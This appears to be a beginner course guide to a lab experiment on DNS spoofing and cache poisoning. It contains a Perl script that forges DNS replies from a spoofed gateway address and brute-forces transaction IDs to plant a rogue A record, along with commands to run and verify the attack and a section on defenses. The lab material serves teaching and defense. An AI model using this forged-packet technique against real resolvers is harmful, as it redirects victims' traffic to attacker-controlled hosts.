# 🎓 Beginner-Friendly Guide to Experiment 17: DNS Spoofing & Cache Poisoning

Welcome! This document explains **everything** happening in Experiment 17 in plain, simple English. Learn how DNS resolution works, how DNS cache poisoning is executed, and how forged UDP packets trick network resolvers.

---

## 💡 1. The Real-World Analogy (What is Happening Here?)

Imagine you want to send a letter to your friend **Alice**:

1. **Normal DNS Lookup:**
   * You don't know Alice's physical home address, so you call the **City Address Registry** (the DNS Server) on the phone: *"What is Alice's address?"*
   * The registry replies: *"Alice lives at 100 Main Street"* (Real IP). You send your letter there.

2. **DNS Spoofing / Cache Poisoning Attack:**
   * An attacker listens to your phone line. As soon as you ask *"What is Alice's address?"*, the attacker **hangs up your line or beats the registry to the answer** by shouting back on the phone: *"Alice lives at 33 Thief Avenue!"* (Attacker's IP).
   * Because the attacker's answer arrived **first** and matched your question format (Transaction ID), you believe it!
   * You write *"Alice = 33 Thief Avenue"* in your personal address book (**DNS Cache**). For the next 24 hours, every letter intended for Alice goes straight to the thief's house!

---

## 🔍 2. "What Thing Is What?" (Glossary of Key Terms)

| Term | What It Means in Simple Words |
| :--- | :--- |
| **DNS (Domain Name System)** | The "phonebook of the Internet" that converts human-friendly names (e.g., `google.com`) into computer IP addresses (`142.250.190.46`). |
| **DNS Resolver** | A client or local server program that queries DNS servers to look up domain IP addresses. |
| **UDP (User Datagram Protocol)** | A lightweight, fast network protocol used by DNS. Unlike TCP, UDP has **no handshake** and **no connection state**, making it easy to forge/spoof! |
| **Port 53** | The standard UDP/TCP network port reserved for DNS traffic. |
| **DNS Transaction ID (TXID)** | A 16-bit identifier number (0 to 65535) randomly generated for each query. A DNS response MUST match this number to be accepted. |
| **A Record (Address Record)** | A DNS entry mapping a hostname to an IPv4 address (e.g., `moonshine.ecn.purdue.edu` $\rightarrow$ `10.0.0.3`). |
| **DNS Cache** | Temporary local memory where a computer stores recently resolved IP addresses to avoid asking the DNS server every time. |
| **Cache Poisoning** | Forcing a target's DNS cache to store a fake IP mapping, redirecting future traffic to a malicious server. |
| **TTL (Time to Live)** | The duration (in seconds) a DNS response is allowed to remain in a cache before expiring. |

---

## 🏗️ 3. Lab Network Architecture

All scripts run inside isolated **Docker Containers** connected via a virtual bridge network:

```text
+------------------------------------------------------------------+
|                     HOST MACHINE (Windows/Linux)                 |
|  +--------------------------------------------------------------+|
|  |           Docker Bridge Network: lab_net (10.0.0.0/24)       ||
|  |                                                              ||
|  |   +-----------------+         +---------------------+       ||
|  |   |  attacker_node  |         |     victim_node     |       ||
|  |   |  (Attacker)     |         |     (Resolver)      |       ||
|  |   |  IP: 10.0.0.3   |========>|  IP: 10.0.0.8       |       ||
|  |   |  Sends Spoofed  | Forged  |  Queries for        |       ||
|  |   |  DNS Replies    | UDP 53  |  moonshine.ecn...   |       ||
|  |   +-----------------+         +---------------------+       ||
|  |           ^                              |                   ||
|  |           | (Spoofs Gateway 10.0.0.1)   v                   ||
|  |     +-----------------------------------------+              ||
|  |     | Legitimate DNS Gateway (IP: 10.0.0.1)   |              ||
|  |     +-----------------------------------------+              ||
|  +--------------------------------------------------------------+|
+------------------------------------------------------------------+
```

---

## ⚙️ 4. Detailed Step-by-Step Breakdown of Code & Files

### File 1: `dns_spoofing_attack.pl` (Perl DNS Spoofing Script)
This script crafts raw UDP packets containing fake DNS responses and sends them to the victim container.

```perl
# Target configuration
my $sourceIP = '10.0.0.1';     # Pretend to be the real DNS gateway
my $destIP   = '10.0.0.8';     # Victim's IP address
my $destUDP  = 33333;          # Victim resolver UDP port
my $sourcePort = 53;           # Standard DNS port

my $domain_name = "moonshine.ecn.purdue.edu";
my $rougeIP     = '10.0.0.3'; # Rogue IP to inject into victim cache

# Loop through a range of guessed DNS Transaction IDs
while($first_dns_id < $last_dns_id) {
    # 1. Create a DNS response packet structure
    my $dns_packet = Net::DNS::Packet->new($domain_name, "A", "IN");
    $dns_packet->header->qr(1);                    # qr(1) means "This is a Response"
    $dns_packet->header->id($first_dns_id + 1);     # Set guessed Transaction ID

    # 2. Push fake Resource Record (A Record pointing to rogue IP 10.0.0.3)
    $dns_packet->push("pre", rr_add($domain_name . ". 86400 A " . $rougeIP));

    # 3. Encapsulate into raw UDP/IP packet with spoofed source IP (10.0.0.1)
    my $udp_packet = new Net::RawIP({
        ip  => { saddr => $sourceIP, daddr => $destIP },
        udp => { source => $sourcePort, dest => $destUDP }
    });
    $udp_packet->set({ udp => { data => $dns_packet->data } });

    # 4. Send the packet out
    $udp_packet->send($interval, $quantity);
}
```

---

### How the Attack Works (Sequence Diagram)

```text
Victim (10.0.0.8)             Attacker (10.0.0.3)          Real DNS (10.0.0.1)
   |                                 |                                |
   |--- 1. Query: IP for domain? --->|                                |
   |    (TXID: 21, Port: 33333)      |------------------------------->|
   |                                 | (Also sees or guesses query)   |
   |                                 |                                |
   |<-- 2. FORGED Response ----------|                                |
   |    From: 10.0.0.1:53            |                                |
   |    TXID: 21                     |                                |
   |    Answer: 10.0.0.3 (Attacker)  |                                |
   |                                 |                                |
   | [VICTIM ACCEPTS FORGED          |                                |
   |  RESPONSE & STORES IN CACHE]    |                                |
   |                                 |                                |
   |<-- 3. REAL Response ------------|--------------------------------|
   |    From: 10.0.0.1:53            | (Arrives late -> DROPPED!)     |
   |    Answer: 128.46.x.x           |                                |
```

#### Why Does the Attack Succeed?
1. **Speed Race:** UDP is connectionless. The first valid-looking response received by the victim wins; all later responses are ignored.
2. **Transaction ID Matching:** The attacker tries matching TXIDs ($20, 21, 22\dots$). When the guessed TXID matches the query, the victim accepts it as legitimate.
3. **IP Spoofing:** The packet header states `saddr = 10.0.0.1` (the Gateway), tricking the victim into believing the packet came from the official DNS server.

---

## 📊 5. Expected Results & Verification

| Action | Command / Method | Observed Result |
| :--- | :--- | :--- |
| **Start Listener/Query** | `dig @10.0.0.1 moonshine.ecn.purdue.edu` | Victim sends query on UDP port 33333. |
| **Launch Attack** | `perl dns_spoofing_attack.pl` | Crafts and floods forged UDP DNS responses. |
| **Cache Check** | `dig moonshine.ecn.purdue.edu` | Resolves to `10.0.0.3` (Attacker IP) instead of genuine Purdue IP! |
| **Inspect Packets** | `tcpdump -vvv -nn -i eth0 udp port 53` | Shows fake DNS answer arriving with TTL 86400 pointing to `10.0.0.3`. |

---

## 🛡️ 6. Modern Protections Against DNS Spoofing

1. **DNSSEC (DNS Security Extensions):** Digitally signs DNS records using public key cryptography. If an attacker tampers with the response, the signature fails validation and the fake packet is discarded.
2. **Source Port Randomization:** Modern DNS resolvers pick a random UDP source port (out of ~65,000) for every query, requiring attackers to guess both the 16-bit TXID AND the 16-bit UDP port ($2^{32} \approx 4.2$ billion combinations!).
3. **DoH / DoT (DNS over HTTPS / TLS):** Encrypts DNS queries inside HTTPS/TLS tunnels, preventing attackers from eavesdropping or tampering with queries on local networks.

---

## 🌟 Summary Checklist
* ✅ **DNS** maps hostnames to IP addresses using UDP port 53.
* ✅ **DNS Spoofing** relies on beating legitimate DNS server replies with forged packets.
* ✅ **UDP header spoofing** allows setting the source IP to `10.0.0.1` (Gateway).
* ✅ **DNSSEC & Port Randomization** are the primary defenses against cache poisoning.
